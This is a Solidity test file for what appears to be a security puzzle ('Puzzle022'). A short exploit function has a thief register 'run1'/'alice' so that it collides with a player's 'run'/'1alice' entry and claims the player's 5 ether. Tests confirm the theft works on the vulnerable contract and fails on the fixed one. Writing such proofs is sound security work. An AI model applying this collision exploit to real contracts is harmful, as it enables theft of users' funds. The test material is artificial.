// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {PrizeDesk} from "../src/PrizeDesk.sol";
import {PrizeDeskFixed} from "../src/PrizeDeskFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function warp(uint256) external; }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IP { function join(string calldata, string calldata) external; function fund(string calldata, string calldata) external payable; function claim(string calldata, string calldata) external; }
contract Puzzle022Test {
    address player = address(0xB0B); address thief = address(0xBAD);
    function _deploy(bool f) internal returns (IP p) { p = f ? IP(address(new PrizeDeskFixed())) : IP(address(new PrizeDesk())); vm.prank(player); p.join("run", "1alice"); p.fund{value: 5 ether}("run", "1alice"); }
    function exploitExt(IP p) external { vm.prank(thief); p.join("run1", "alice"); vm.prank(thief); p.claim("run1", "alice"); }
    function test_exploitWorksOnVulnerable() public { IP p = _deploy(false); this.exploitExt(p); require(thief.balance == 5 ether, "prize stolen"); }
    function test_exploitFailsOnFixed() public { IP p = _deploy(true); this.exploitExt(p); require(thief.balance == 0 && address(p).balance == 5 ether, "safe"); _claim(p); }
    function _claim(IP p) internal { vm.prank(player); p.claim("run", "1alice"); require(player.balance == 5 ether, "player paid"); }
    function test_normalUseVulnerable() public { _claim(_deploy(false)); }
    function test_normalUseFixed() public { _claim(_deploy(true)); }
}
